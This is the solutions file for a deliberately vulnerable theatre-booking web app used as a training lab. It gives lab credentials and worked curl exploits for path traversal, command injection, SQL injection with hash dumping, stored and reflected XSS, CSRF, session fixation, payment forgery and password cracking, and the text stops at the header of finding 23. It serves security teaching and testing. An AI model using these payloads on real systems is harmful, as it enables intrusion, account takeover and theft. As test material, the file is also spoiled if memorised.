# Larkspur Playhouse: Solutions

> **SPOILERS. Stop here if you have not finished the test.** This file explains every finding.

---

## 1. Technology stack

| Layer | Technology |
|---|---|
| Language and framework | Perl 5.36, Mojolicious (pre-forking server), embedded Perl templates |
| Database | SQLite, one file inside the container |
| Browser | jQuery 1.9.1, Handlebars 4.0.11, hand-written CSS |
| Internal service | Till bridge on `127.0.0.1:7070`, inside the container only |

## 2. Credentials

| Role | Email | Password | How a tester gets it |
|---|---|---|---|
| Member | nell.ashby@mail.example | Velvet-Row-Seven | Given in the README |
| Member | owen.tadley@mail.example | butterfly | Finding 19 |
| Member | harriet.quill@mail.example | Marginalia&Ink4 | Not needed, see finding 21 |
| Crew | kofi.mensah@larkspurplayhouse.example | Lantern-Gel-L201 | Not needed, see finding 16 |
| Manager | beatrix.lorne@larkspurplayhouse.example | Overture-Bassoon-58 | Finding 23, or 15 and 11 |

The manager has two-step sign-in, key `KR4WY5DFNRQXGZLSMVXGIZJT`. Press room passcode: `house-lights-down`.

## 3. Lab containment

| Flaw | What works | What is blocked |
|---|---|---|
| Path traversal | `/etc/passwd`, `/etc/hosts` | Every other file outside the programme folder |
| Command injection | `id`, `whoami`, `pwd`, `uname` | Any other command, redirection, `$( )` and backticks |
| Script injection | Any payload without a script tag or `alert` | `<script>` and the word `alert` are removed |
| SQL injection | Reading the whole database | Writing, stacked statements |
| SSRF | `http` and `https` to loopback and private addresses | Public addresses, other schemes |

---

## 4. Vulnerability matrix

| # | OWASP 2025 | CWE | Severity | Vulnerability | Location |
|---|---|---|---|---|---|
| 1 | A01 | CWE-22 | High | Path traversal through the browser language | `GET /shows/{show}/programme`, header `Accept-Language` |
| 2 | A01 | CWE-352 | Medium | Cross-site request forgery when the referrer is missing | `POST /account/details` and every other form |
| 3 | A01 | CWE-548 | High | Directory listing for JSON clients | `GET /media/` and folders below it, header `Accept: application/json` |
| 4 | A01 | CWE-918 | High | Server-side request forgery in the calendar check | `POST /account/calendar` (`address`) |
| 5 | A02 | CWE-615 | High | Passcode in a comment inside a picture | `/media/house/house-plan.svg` |
| 6 | A02 | CWE-942 | Medium | CORS pattern has no end | `GET /api/patron` |
| 7 | A02 | CWE-526 | High | Environment exposed by the status service | `GET /api/status?show=runtime` |
| 8 | A02 | CWE-1004 | Low | Session cookie can be read by scripts | `Set-Cookie: lp_visit` |
| 9 | A03 | CWE-1395, CWE-1035 | Medium | Outdated browser libraries | `/assets/jquery.min.js`, `/assets/handlebars.min.js` |
| 10 | A04 | CWE-319 | Medium | No transport encryption | Whole site |
| 11 | A04 | CWE-328, CWE-916 | High | Only the first eight characters of a password count | `POST /sign-in`, column `patrons.password` |
| 12 | A05 | CWE-77 (CWE-78) | Critical | Command injection in the cue sheet name | `GET /stage-door/cues?sheet=` |
| 13 | A05 | CWE-80 (CWE-79) | Medium | Reflected cross-site scripting in the show address | `GET /shows/{anything}` |
| 14 | A05 | CWE-80 (CWE-79) | High | Stored cross-site scripting on the seat plan | `POST /name-a-seat` (`dedication`), shown on every Main House seat plan |
| 15 | A05 | CWE-89 | Critical | SQL injection in the name of a filter | `GET /api/performances?{name}=` |
| 16 | A06 | CWE-266 | Critical | A company email address gives staff access | `POST /account/details` (`email`) |
| 17 | A06 | CWE-1021 | Low | Framing protection that browsers ignore | All pages |
| 18 | A07 | CWE-287 | Critical | The API does not wait for the second sign-in step | `POST /api/patron/two-step`, `GET /api/patron` |
| 19 | A07 | CWE-307 | Medium | Sign-in limit counts spellings, not accounts | `POST /sign-in` |
| 20 | A07 | CWE-384 | Medium | Session fixation when the basket is not empty | `POST /sign-in`, cookie `lp_visit` |
| 21 | A07 | CWE-640 | High | Password reset link sent to a second address | `POST /forgotten` (`email` twice) |
| 22 | A08 | CWE-345 (CWE-354) | High | A cancelled payment can be turned into a paid one | `GET /checkout/return?order=&result=&seal=` |
| 23 | A09 | CWE-532 | High | Passwords and reset links in the house log | `GET /stage-door/log` |
| 24 | A10 | CWE-755 (CWE-636) | Medium | Friends discount is given when the check fails | `POST /basket/friend-card` (`card`) |
| 25 | A01 | CWE-639 | High | Take a ticket that belongs to another member | `POST /account/tickets/send` (`ticket`) |
| 26 | A01 | CWE-698 (CWE-285) | High | Private page sent along with a redirect | `GET /stage-door/reports` |

Severity: 4 Critical, 12 High, 8 Medium, 2 Low.

**Attack chains**

1. **Visitor to manager, through staff:** 16 (crew access), 23 (password in the log), 18 (skip the code).
2. **Visitor to manager, through the database:** 15 (hashes), 11 (crack eight characters), 18.
3. **Visitor to member:** 26 or 5 (addresses), then 19 (guess) or 21 (reset link).
4. **Member to commands on the server:** 16, then 12.
5. **Free theatre:** 5 (press code), 22 (payment result), 24 (discount), 25 (take a ticket).
6. **Visitor to the tills:** 7 (internal address), 4 (refund PIN).

---

## 5. Setup for the commands

Run the blocks in order, in one bash shell on the lab machine, against freshly reset data.

```bash
U=http://127.0.0.1:8120; J=/tmp/lp-member.jar; K=/tmp/lp-other.jar; rm -f $J $K
login(){ rm -f $1; curl -s -o /dev/null -c $1 "$U/sign-in" --data-urlencode "email=$2" --data-urlencode "password=$3"; }
login $J nell.ashby@mail.example Velvet-Row-Seven
curl -s -b $J "$U/account" | grep -o 'Hello, Nell'
```

---

## 6. Details

### 1. Path traversal through the browser language (CWE-22)

- **OWASP:** A01:2025 Broken Access Control · **Severity:** High
- **File:** `Controller/Public.pm` (`programme`), `Fence.pm` (`readable`)
- **Endpoint:** `GET /shows/{show}/programme`, header `Accept-Language` · **Attack surface:** Anonymous, request header
- **Description:** The programme file is chosen by the language code in the `Accept-Language` header. The code is joined to a folder path without a check.
- **Educational objective:** Treat every header as input. Notice when a response says it depends on a header.
- **Discovery:** The programme page says it follows your browser language. The reply carries `Vary: Accept-Language` and `Content-Language`. Send `fr` and the page is French. Send `de` and the page repeats your value: "We don't have this programme in “de” yet". The value picks a file.
- **Validation:**

```bash
curl -s -i "$U/shows/the-hollow-hill/programme" -H 'Accept-Language: fr' | grep -iE '^(vary|content-language)'
curl -s "$U/shows/the-hollow-hill/programme" -H 'Accept-Language: ../../../../../etc/passwd' | grep -E 'root:|playhouse:'
```

- **Expected output contains:** `root:x:0:0`
- **Impact:** Any visitor can read files outside the programme folder. The lab serves only `/etc/passwd` and `/etc/hosts` from outside it.
- **Remediation:** Keep a fixed list of languages per show and pick from it.

### 2. Cross-site request forgery when the referrer is missing (CWE-352)

- **OWASP:** A01:2025 Broken Access Control · **Severity:** Medium
- **File:** `Playhouse.pm` (`before_dispatch`)
- **Endpoint:** `POST /account/details` and every other form · **Attack surface:** Any page a signed-in member visits
- **Description:** Forms have no token. The only defence compares the `Referer` header with the host, and it is skipped when the header is absent. The attacker decides whether it is sent.
- **Educational objective:** Test a defence with the value wrong and with the value missing.
- **Discovery:** No form has a token. A request with a foreign `Referer` gets "That form came from another website". Remove the header and the same request works.
- **Validation:**

```bash
D='name=Nell Ashby&email=nell.ashby@mail.example&phone=0&town=Forged'
curl -s -b $J "$U/account/details" -d "$D" -H 'Referer: http://evil.example/' | grep -o 'That form came from another website'
curl -s -L -b $J "$U/account/details" -d "$D" | grep -o 'value="Forged"'
cat > /tmp/csrf.html <<H
<meta name="referrer" content="no-referrer">
<form method="post" action="$U/account/details"><input name="name" value="Nell Ashby"><input name="email" value="attacker@mail.example"></form>
<script>document.forms[0].submit()</script>
H
```

- **Expected output contains:** `value="Forged"`
- **Impact:** A hostile page can change a member's email address, then use the forgotten password page to take the account. The cookie has no `SameSite` value. Browsers that default to `Lax` still send it on a form post for two minutes after it is set, and always from another port on the same host.
- **Remediation:** Use a token tied to the session. Refuse a state change when both `Origin` and `Referer` are missing. Set `SameSite`.

### 3. Directory listing for JSON clients (CWE-548)

- **OWASP:** A01:2025 Broken Access Control · **Severity:** High
- **File:** `Controller/Public.pm` (`media`)
- **Endpoint:** `GET /media/` and folders below it, header `Accept: application/json` · **Attack surface:** Anonymous
- **Description:** A folder gives a 404 page to a browser, but a client that asks for JSON gets the list of files. The archive page depends on this. The whole media tree is open, not only the playbills.
- **Educational objective:** Replay script requests, then walk up the path. Compare replies for different `Accept` headers.
- **Discovery:** Watch the archive page load. The script asks for `/media/playbills/` with `Accept: application/json` and gets a file list. Ask for the parent folder with the same header.
- **Validation:**

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$U/media/"
curl -s "$U/media/" -H 'Accept: application/json'; echo
curl -s "$U/media/payroll/" -H 'Accept: application/json'; echo
curl -s "$U/media/payroll/casual-staff-november.csv" | head -3
```

- **Expected output contains:** `Imani Crowther`
- **Impact:** Names, National Insurance numbers, bank details and pay of casual staff are public.
- **Remediation:** List only the playbill folder. Move payroll files off the web server.

### 4. Server-side request forgery in the calendar check (CWE-918)

- **OWASP:** A01:2025 Broken Access Control · **Severity:** High
- **File:** `Controller/Account.pm` (`check_calendar`)
- **Endpoint:** `POST /account/calendar` (`address`) · **Attack surface:** Signed-in member
- **Description:** The server fetches any link and shows the reply when it is not a calendar. The filter blocks the text `localhost`, `127.` and `::1`, not the address the name leads to. It is also not applied to redirects.
- **Educational objective:** Get past a text filter with other spellings of an address, and use errors to scan ports.
- **Discovery:** `http://127.0.0.1/` gives "Use the public link to your calendar". `0.0.0.0`, `2130706433` or a redirect from your own server is accepted. Closed ports say "We could not reach that address" and open ones show the reply. Finding 7 names port 7070, and scanning ports finds it too.
- **Validation:**

```bash
cal(){ curl -s -b $J "$U/account/calendar" --data-urlencode "address=$1" | sed 's/&quot;/"/g'; }
cal 'http://127.0.0.1:7070/' | grep -o 'Use the public link[^<]*'
cal 'http://0.0.0.0:7070/' | grep -o '<pre>.*</pre>'
cal 'http://2130706433:7070/settings' | grep -o '<pre>.*</pre>'
```

- **Expected output contains:** `refund_pin`
- **Impact:** Reads the till bridge, which only listens inside the container: card acquirer key, refund PIN and operator codes. The lab allows loopback and private addresses only.
- **Remediation:** Resolve the name, refuse private and loopback addresses, repeat for each redirect and connect to the address you checked. Do not show the reply.

### 5. Passcode in a comment inside a picture (CWE-615)

- **OWASP:** A02:2025 Security Misconfiguration · **Severity:** High
- **File:** `content/media/house/house-plan.svg`
- **Endpoint:** `/media/house/house-plan.svg` · **Attack surface:** Anonymous
- **Description:** The seating plan is an SVG file. A note between two staff members was left in it, with the address and passcode of the press room.
- **Educational objective:** Read every text file the site serves, including pictures.
- **Discovery:** The seat page and the visit page link the house plan. Open it as text.
- **Validation:**

```bash
curl -s "$U/media/house/house-plan.svg" | grep -A3 '<!--'
curl -s -L -c $K -b $K "$U/press-room" -d passcode=house-lights-down | grep -oE '[a-z.]+@mail.example|<b>PRESSNIGHT</b>|The Glass Bailiff'
```

- **Expected output contains:** `<b>PRESSNIGHT</b>`
- **Impact:** Opens the press room: an embargoed announcement, critics' contact details and a code that makes two seats free on every order. The email addresses help findings 19 and 21.
- **Remediation:** Strip comments from exported pictures. Give each critic a personal invitation, and change the passcode and code.

### 6. CORS pattern has no end (CWE-942)

- **OWASP:** A02:2025 Security Misconfiguration · **Severity:** Medium
- **File:** `Controller/Api.pm` (`_cors`)
- **Endpoint:** `GET /api/patron` · **Attack surface:** Signed-in member (victim)
- **Description:** The allowed origin is checked with a pattern that fixes the start of the name and not the end. `www.larkspurplayhouse.example.evil.example` passes and is allowed with credentials.
- **Educational objective:** Vary a trusted origin at both ends.
- **Discovery:** The reply always names `https://tickets.larkspurplayhouse.example` and allows credentials. An unknown origin is not reflected. Add text after the trusted name.
- **Validation:**

```bash
curl -s -i -b $J "$U/api/patron" -H 'Origin: https://evil.example' | grep -i allow-origin
curl -s -i -b $J "$U/api/patron" -H 'Origin: https://www.larkspurplayhouse.example.evil.example' | grep -iE 'access-control|"email"' | cut -c1-160
```

- **Expected output contains:** `Access-Control-Allow-Origin: https://www.larkspurplayhouse.example.evil.example`
- **Impact:** A site on a look-alike name can read a member's name, email, phone and tickets. Browser `SameSite` defaults reduce this for cross-site requests.
- **Remediation:** Compare the whole origin with a fixed list.

### 7. Environment exposed by the status service (CWE-526)

- **OWASP:** A02:2025 Security Misconfiguration · **Severity:** High
- **File:** `Controller/Api.pm` (`status`)
- **Endpoint:** `GET /api/status?show=runtime` · **Attack surface:** Anonymous
- **Description:** The status page asks for named sections. An unknown name returns the full list of sections, including one the page never uses. That section prints the environment.
- **Educational objective:** Send a wrong value on purpose and read the error.
- **Discovery:** The status page calls `/api/status?show=website,boxoffice,cards,letters`. Ask for a section that does not exist.
- **Validation:**

```bash
curl -s "$U/api/status?show=x"; echo
curl -s "$U/api/status?show=runtime" | tr ',' '\n' | grep -E 'SECRET|TOKEN|PASS|URL'
```

- **Expected output contains:** `CARD_DESK_SECRET`
- **Impact:** Leaks the card desk signing key (finding 22 can then be forged from nothing), the mailroom password, the backup passphrase and the address used in finding 4.
- **Remediation:** Remove the section. Never return environment values, and keep errors short.

### 8. Session cookie can be read by scripts (CWE-1004)

- **OWASP:** A02:2025 Security Misconfiguration · **Severity:** Low
- **File:** `Playhouse.pm` (`new_visit`)
- **Endpoint:** `Set-Cookie: lp_visit` · **Attack surface:** Anonymous
- **Description:** The session cookie has no `HttpOnly`, `Secure` or `SameSite` value.
- **Educational objective:** Link cookie flags to script injection and forgery.
- **Discovery:** Look at the reply to a sign-in.
- **Validation:**

```bash
curl -s -i "$U/sign-in" --data-urlencode email=nell.ashby@mail.example -d password=Velvet-Row-Seven | grep -i set-cookie
```

- **Expected output contains:** `lp_visit=`
- **Impact:** Script injection (findings 13 and 14) can steal the session.
- **Remediation:** Add `HttpOnly`, `Secure` and `SameSite=Lax`.

### 9. Outdated browser libraries (CWE-1395, CWE-1035)

- **OWASP:** A03:2025 Software Supply Chain Failures · **Severity:** Medium
- **File:** `public/assets/`
- **Endpoint:** `/assets/jquery.min.js`, `/assets/handlebars.min.js` · **Attack surface:** Anonymous
- **Description:** Every page loads jQuery 1.9.1. The archive page loads Handlebars 4.0.11.
- **Educational objective:** Name the version, then match it to published advisories.
- **Discovery:** Read the first lines of both files, or run Retire.js.
- **Validation:**

```bash
curl -s "$U/assets/jquery.min.js" | head -c 40; echo
curl -s "$U/assets/handlebars.min.js" | grep -m1 -o 'handlebars v[0-9.]*'
```

- **Expected output contains:** `jQuery v1.9.1`
- **Impact:** jQuery 1.9.1 is affected by CVE-2015-9251, CVE-2019-11358, CVE-2020-11022 and CVE-2020-11023. Handlebars 4.0.11 is affected by CVE-2019-19919, CVE-2021-23369 and CVE-2021-23383. The site compiles only its own template, so report the components and not a working exploit.
- **Remediation:** Update both, record versions and scan dependencies in the build.

### 10. No transport encryption (CWE-319)

- **OWASP:** A04:2025 Cryptographic Failures · **Severity:** Medium
- **File:** `docker-compose.yml`, `start.sh`
- **Endpoint:** Whole site · **Attack surface:** Network position
- **Description:** The site uses HTTP only. It does not redirect to HTTPS and sends no HSTS header.
- **Educational objective:** Check transport for sign-in, session and payment pages.
- **Discovery:** Look at the address bar, then at the headers of the sign-in and card pages.
- **Validation:**

```bash
curl -s -o /dev/null -w '%{scheme} %{http_code}\n' "$U/sign-in" | tr a-z A-Z
curl -s -i "$U/sign-in" | grep -ic strict-transport || true
```

- **Expected output contains:** `HTTP 200`
- **Impact:** Anyone on the path can read passwords, session cookies and card numbers.
- **Remediation:** Serve HTTPS only, redirect HTTP and send HSTS.

### 11. Only the first eight characters of a password count (CWE-328, CWE-916)

- **OWASP:** A04:2025 Cryptographic Failures · **Severity:** High
- **File:** `Store.pm` (`hash_password`)
- **Endpoint:** `POST /sign-in`, column `patrons.password` · **Attack surface:** Anonymous; hashes follow finding 15
- **Description:** Passwords are stored with the old DES `crypt` function. It ignores everything after the eighth character and is very fast to guess.
- **Educational objective:** Test how a password is compared, not only how long it must be.
- **Discovery:** Sign in with your own password and change its end. It still works. Cut it to seven characters and it fails. Finding 15 shows 13-character hashes, the DES `crypt` format.
- **Validation:**

```bash
for p in Velvet-Row-Seven Velvet-RXXXX Velvet-; do curl -s -o /dev/null -w "$p %{http_code}\n" "$U/sign-in" --data-urlencode email=nell.ashby@mail.example -d "password=$p"; done
perl -e 'print crypt("Velvet-Row-Seven","ab") eq crypt("Velvet-R","ab") ? "same hash\n" : "different\n"'
# crack: john --format=descrypt --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt   (add --rules=Single for the manager)
```

- **Expected output contains:** `Velvet-RXXXX 302`
- **Impact:** Long passwords are no safer than eight characters. The manager's `Overture-Bassoon-58` falls as `Overture`.
- **Remediation:** Use Argon2id or bcrypt with a salt per user, and rehash at the next sign-in.

### 12. Command injection in the cue sheet name (CWE-77 (CWE-78))

- **OWASP:** A05:2025 Injection · **Severity:** Critical
- **File:** `Controller/Crew.pm` (`cues`), `Fence.pm` (`sheet`)
- **Endpoint:** `GET /stage-door/cues?sheet=` · **Attack surface:** Company account (finding 16)
- **Description:** The file is opened with the two-argument form of Perl `open`. A name that ends in a pipe is run as a command and its output becomes the file content.
- **Educational objective:** Try the pipe at the end of a value as well as at the start.
- **Discovery:** A made-up name gives `Couldn't open zzz.cue: No such file or directory`, so the value reaches a file call. A path with `/` is refused. A name that ends in `|` gives an empty sheet and no error. Put a command before the pipe. Common lists include `|id|` and `;id|`.
- **Validation:**

```bash
login $K kofi.mensah@larkspurplayhouse.example Lantern-Gel-L201     # or the account from finding 16
cue(){ curl -s -G -b $K "$U/stage-door/cues" --data-urlencode "sheet=$1" | tr '\n' ' ' | grep -oE '<pre>[^<]*</pre>|Couldn[^<]*|This sheet is empty'; }
cue 'zzz.cue'
cue 'zzz.cue|'
cue 'id|'
cue 'uname -a|'
```

- **Expected output contains:** `uid=`
- **Impact:** Runs commands as the web user. The lab allows `id`, `whoami`, `pwd` and `uname`.
- **Remediation:** Use the three-argument `open` with a fixed `<` mode, and choose the file from a list.

### 13. Reflected cross-site scripting in the show address (CWE-80 (CWE-79))

- **OWASP:** A05:2025 Injection · **Severity:** Medium
- **File:** `Controller/Public.pm` (`_missing_show`), `no_show.html.ep`
- **Endpoint:** `GET /shows/{anything}` · **Attack surface:** Anonymous, needs a click
- **Description:** The "We can't find that show" page repeats the name from the path without encoding. Only script tags and the word `alert` are removed.
- **Educational objective:** Treat path parts as input, not only parameters.
- **Discovery:** Open `/shows/something-else`. The page says there is nothing called “something else”. Other missing pages do not repeat the address.
- **Validation:**

```bash
curl -s "$U/shows/%3Cimg%20src=x%20onerror=confirm(document.domain)%3E" | grep -o '<img src=x[^>]*>'
# browser: /shows/<img src=x onerror=confirm(document.domain)>
```

- **Expected output contains:** `<img src=x onerror=confirm(document.domain)>`
- **Impact:** Runs script in the site for anyone who follows the link, and can read the cookie (finding 8).
- **Remediation:** Encode on output. Removing words is not a defence.

### 14. Stored cross-site scripting on the seat plan (CWE-80 (CWE-79))

- **OWASP:** A05:2025 Injection · **Severity:** High
- **File:** `Controller/Public.pm` (`add_plaque`), `site.js` (`show`)
- **Endpoint:** `POST /name-a-seat` (`dedication`), shown on every Main House seat plan · **Attack surface:** Signed-in member; every buyer is a victim
- **Description:** The plaque text is encoded on the plaque wall. The seat plan loads the same text as JSON and writes it into the tooltip as HTML.
- **Educational objective:** Follow stored text to every place that shows it.
- **Discovery:** The page says visitors can read plaques on the seat plan too. The wall is safe, so check the second place. `/api/performances/{id}/seats` returns the text as it was typed.
- **Validation:**

```bash
curl -s -L -b $J "$U/name-a-seat" -d seat=K9 --data-urlencode 'dedication=<img src=x onerror=confirm(document.cookie)>' | grep -o '&lt;img src=x[^/]*'
ID=$(curl -s "$U/api/performances?space=Main%20House" | grep -oP '"id":\K\d+' | head -1)
curl -s "$U/api/performances/$ID/seats" | grep -oP '"plaque":"[^"]*onerror[^"]*"'
# browser: open /performances/$ID and point at seat K9
```

- **Expected output contains:** `onerror=confirm(document.cookie)`
- **Impact:** Runs for every visitor who points at, or tabs to, that seat on any Main House performance.
- **Remediation:** Write the text with `.text()`, not `.html()`.

### 15. SQL injection in the name of a filter (CWE-89)

- **OWASP:** A05:2025 Injection · **Severity:** Critical
- **File:** `Controller/Api.pm` (`performances`)
- **Endpoint:** `GET /api/performances?{name}=` · **Attack surface:** Anonymous
- **Description:** Filter values are quoted correctly. The parameter name is used as a column name with no check.
- **Educational objective:** Test parameter names as well as values.
- **Discovery:** The listing calls `/api/performances?genre=drama`. Quotes in the value do nothing. Add any other parameter, for example `colour=red`, and the error is `no such column: colour`. The name goes into the query.
- **Validation:**

```bash
curl -s "$U/api/performances?colour=red"; echo
curl -s "$U/api/performances?1%3D0%20UNION%20SELECT%201,name,sql,4,5,6,7%20FROM%20sqlite_master--%20-=1" | grep -o 'CREATE TABLE patrons ([^)]*'
curl -s "$U/api/performances?1%3D0%20UNION%20SELECT%20id,email,password,role,name,two_step_key,7%20FROM%20patrons--%20-=1" | tr '{' '\n' | grep manager
# sqlmap -u "$U/api/performances?price_from*=1900" --batch --dbms=sqlite --technique=U --union-cols=7 --tamper=charencode --skip-waf --suffix="-- -" -T patrons -C email,password --dump
```

- **Expected output contains:** `beatrix.lorne@larkspurplayhouse.example`
- **Impact:** Reads the whole database: password hashes (finding 11), two-step keys and orders. The connection is read only.
- **Remediation:** Accept only known filter names and map each one to a column.

### 16. A company email address gives staff access (CWE-266)

- **OWASP:** A06:2025 Insecure Design · **Severity:** Critical
- **File:** `Controller/Account.pm` (`save_details`)
- **Endpoint:** `POST /account/details` (`email`) · **Attack surface:** Signed-in member
- **Description:** Anyone whose address ends in the company name becomes crew. The join page refuses such addresses. The details page does not, and it never checks that you own the address.
- **Educational objective:** When one page refuses a value, try the other pages that set it.
- **Discovery:** Join with an address at `larkspurplayhouse.example` (the contact page shows the format). The refusal explains that these addresses "get stage door access". Create a normal account, then change its address.
- **Validation:**

```bash
rm -f $K; N=$RANDOM
curl -s -c $K "$U/join" -d "name=Quinn&email=q$N@larkspurplayhouse.example&password=Practice-Pass-1" | grep -o 'Playhouse addresses belong[^<]*'
rm -f $K; curl -s -o /dev/null -c $K "$U/join" -d "name=Quinn&email=q$N@mail.example&password=Practice-Pass-1"
curl -s -o /dev/null -w 'before %{http_code}\n' -b $K "$U/stage-door"
curl -s -o /dev/null -b $K "$U/account/details" -d "name=Quinn&email=q$N@larkspurplayhouse.example"
curl -s -o /dev/null -w 'after %{http_code}\n' -b $K "$U/stage-door"
```

- **Expected output contains:** `after 200`
- **Impact:** Any member becomes staff: door lists, cue sheets (finding 12) and the house log (finding 23).
- **Remediation:** Give roles by hand, never from an address. Confirm a new address before it is used.

### 17. Framing protection that browsers ignore (CWE-1021)

- **OWASP:** A06:2025 Insecure Design · **Severity:** Low
- **File:** `Playhouse.pm` (`after_dispatch`)
- **Endpoint:** All pages · **Attack surface:** Signed-in member (victim)
- **Description:** Pages send `X-Frame-Options: ALLOW-FROM ...`. Current browsers dropped that value and ignore the whole header. There is no `frame-ancestors` rule.
- **Educational objective:** Read the value of a security header, not only its name.
- **Discovery:** The header is present, so a quick check passes. Put a page in a frame and it loads.
- **Validation:**

```bash
curl -s -i -b $J "$U/account" | grep -iE 'x-frame-options|content-security-policy'
echo "<iframe src=\"$U/account\" width=900 height=600></iframe>" > /tmp/frame.html   # serve from another port on the same host to keep the session
```

- **Expected output contains:** `ALLOW-FROM`
- **Impact:** Account pages can be framed for clickjacking. Across sites, browsers that default to `SameSite=Lax` show the signed-out page.
- **Remediation:** Send `Content-Security-Policy: frame-ancestors 'self'`.

### 18. The API does not wait for the second sign-in step (CWE-287)

- **OWASP:** A07:2025 Authentication Failures · **Severity:** Critical
- **File:** `Controller/Api.pm` (`_who`), `Playhouse.pm` (`holder`, `me`)
- **Endpoint:** `POST /api/patron/two-step`, `GET /api/patron` · **Attack surface:** Anyone with a password
- **Description:** After the password, the session already belongs to the account and is only marked as waiting. Pages respect the mark. The API does not, and one API call turns two-step sign-in off.
- **Educational objective:** Between two sign-in steps, try every endpoint you know.
- **Discovery:** Turn two-step sign-in on for your own account. The "Turn off" button calls `/api/patron/two-step`. Sign out, sign in with the password only and call the API before the code.
- **Validation:**

```bash
rm -f $K; curl -s -o /dev/null -w '%{redirect_url}\n' -c $K "$U/sign-in" --data-urlencode email=beatrix.lorne@larkspurplayhouse.example -d password=Overture-Bassoon-58   # finding 23
curl -s -o /dev/null -w 'page %{http_code}\n' -b $K "$U/stage-door/people"
curl -s -b $K "$U/api/patron" | grep -o '"role":"[a-z]*"'
curl -s -b $K "$U/api/patron/two-step" -H 'Content-Type: application/json' -d '{"on":false}'; echo
curl -s -o /dev/null -w 'page %{http_code}\n' -b $K "$U/stage-door/people"
```

- **Expected output contains:** `page 200`
- **Impact:** A password alone opens an account that has two-step sign-in, including the manager's.
- **Remediation:** Do not attach the account to the session until both steps are done. Ask for a code before turning two-step off.

### 19. Sign-in limit counts spellings, not accounts (CWE-307)

- **OWASP:** A07:2025 Authentication Failures · **Severity:** Medium
- **File:** `Controller/Door.pm` (`check`)
- **Endpoint:** `POST /sign-in` · **Attack surface:** Anonymous
- **Description:** Five wrong passwords lock an address for ten minutes. The counter uses the address exactly as typed. The account lookup ignores capitals and outer spaces.
- **Educational objective:** When you meet a limit, find out what it counts.
- **Discovery:** After five tries you get "Too many attempts for this address". Change one letter to a capital and you may try again.
- **Validation:**

```bash
V=owen.tadley@mail.example
try(){ curl -s -o /dev/null -w "$1 %{http_code}\n" "$U/sign-in" --data-urlencode "email=$1" -d "password=$2"; }
for i in 1 2 3 4 5; do try $V wrong$i; done
try $V butterfly
try Owen.tadley@mail.example butterfly
```

- **Expected output contains:** `Owen.tadley@mail.example 302`
- **Impact:** One address has thousands of spellings with five tries each. This member's password is on line 32 of `rockyou.txt`.
- **Remediation:** Count by account after cleaning the address, and also by source.

### 20. Session fixation when the basket is not empty (CWE-384)

- **OWASP:** A07:2025 Authentication Failures · **Severity:** Medium
- **File:** `Controller/Door.pm` (`check`)
- **Endpoint:** `POST /sign-in`, cookie `lp_visit` · **Attack surface:** Anonymous attacker, any victim
- **Description:** Sign-in normally gives a new session ID. If the basket holds seats, the old ID is kept so that the basket survives.
- **Educational objective:** Repeat a session test in each state the application can be in.
- **Discovery:** Compare the cookie before and after sign-in. It changes. Add a seat first and repeat. It does not change.
- **Validation:**

```bash
rm -f $K; ID=$(curl -s "$U/api/performances?space=Main%20House" | grep -oP '"id":\K\d+' | tail -1)
SEAT=$(curl -s "$U/api/performances/$ID/seats" | tr '{' '\n' | grep '"sold":false' | grep -oP '"seat":"\K\w+' | head -1)
curl -s -o /dev/null -c $K "$U/basket/add" -d "performance=$ID&seats=$SEAT"      # attacker prepares a session
SID=$(awk '/lp_visit/{print $7}' $K)
curl -s -o /dev/null -H "Cookie: lp_visit=$SID" "$U/sign-in" --data-urlencode email=nell.ashby@mail.example -d password=Velvet-Row-Seven   # victim signs in with it
curl -s -b $K "$U/account" | grep -o 'Hello, Nell'
```

- **Expected output contains:** `Hello, Nell`
- **Impact:** An attacker who plants a cookie, for example through finding 13, shares the session once the victim signs in.
- **Remediation:** Always issue a new ID at sign-in and copy the basket across.

### 21. Password reset link sent to a second address (CWE-640)

- **OWASP:** A07:2025 Authentication Failures · **Severity:** High
- **File:** `Controller/Door.pm` (`send_link`)
- **Endpoint:** `POST /forgotten` (`email` twice) · **Attack surface:** Signed-in member
- **Description:** When `email` is sent twice, the account is looked up with the first value and the letter goes to the last.
- **Educational objective:** Send a parameter twice and watch which value each step uses.
- **Discovery:** Ask for a link for yourself: it appears under Letters. Send the field twice and the page names the last address. Put the victim first and yourself last. Addresses come from findings 5 and 26.
- **Validation:**

```bash
curl -s -b $J "$U/forgotten" -d email=harriet.quill@mail.example -d email=nell.ashby@mail.example | grep -o 'a letter is on its way to [a-z.@]*'
R=$(curl -s -b $J "$U/account/letters" | grep -A4 'Dear Harriet Quill' | grep -oP '/reset/\K[0-9a-f]{32}' | head -1)
curl -s -o /dev/null "$U/reset/$R" -d password=Practice-Pass-2
login $K harriet.quill@mail.example Practice-Pass-2; curl -s -b $K "$U/account" | grep -o 'Hello, Harriet'
```

- **Expected output contains:** `Hello, Harriet`
- **Impact:** Takes over any member account. Staff accounts are refused here.
- **Remediation:** Read one value, refuse repeats, and send only to the address stored with the account.

### 22. A cancelled payment can be turned into a paid one (CWE-345 (CWE-354))

- **OWASP:** A08:2025 Software or Data Integrity Failures · **Severity:** High
- **File:** `Controller/Basket.pm` (`_seal`, `returned`)
- **Endpoint:** `GET /checkout/return?order=&result=&seal=` · **Attack surface:** Signed-in member
- **Description:** The card desk returns the result in the link with a seal. The seal covers only the order number, so the result can be changed.
- **Educational objective:** Work out which fields a signature covers.
- **Discovery:** On the card page, compare "Cancel payment" with a declined card (`4000 0000 0000 0002`). Both links carry the same seal for a different result. Change the result.
- **Validation:**

```bash
FREE=$(curl -s "$U/api/performances/$ID/seats" | tr '{' '\n' | grep '"sold":false' | grep -oP '"seat":"\K\w+' | tail -1)
login $J nell.ashby@mail.example Velvet-Row-Seven
curl -s -o /dev/null -b $J "$U/basket/add" -d "performance=$ID&seats=$FREE"
DESK=$(curl -s -o /dev/null -w '%{redirect_url}' -b $J "$U/checkout" -d name=Nell)
BACK=$(curl -s -b $J "$DESK" | grep -oP 'href="\K/checkout/return[^"]*' | sed 's/&amp;/\&/g'); echo "$BACK"
curl -s -b $J "$U$BACK" | grep -o 'Payment cancelled'
curl -s -L -b $J "$U${BACK/cancelled/paid}" | grep -oE 'You are booked|Paid, [^<]*'
```

- **Expected output contains:** `You are booked`
- **Impact:** Any number of seats without paying.
- **Remediation:** Seal the order, amount and result together, and confirm the payment with the card desk from the server.

### 23. Passwords and reset links in the house log (CWE-532)

- **OWASP:** A09:2025 Security Logging and Alerting Failures · **Severity:** High
- **File:** `Controller/Door.pm` (`check`, `send_link`)
- **Endpoint:** `GET /stage-door/log` · **Attack surface:** Company account (finding 16)
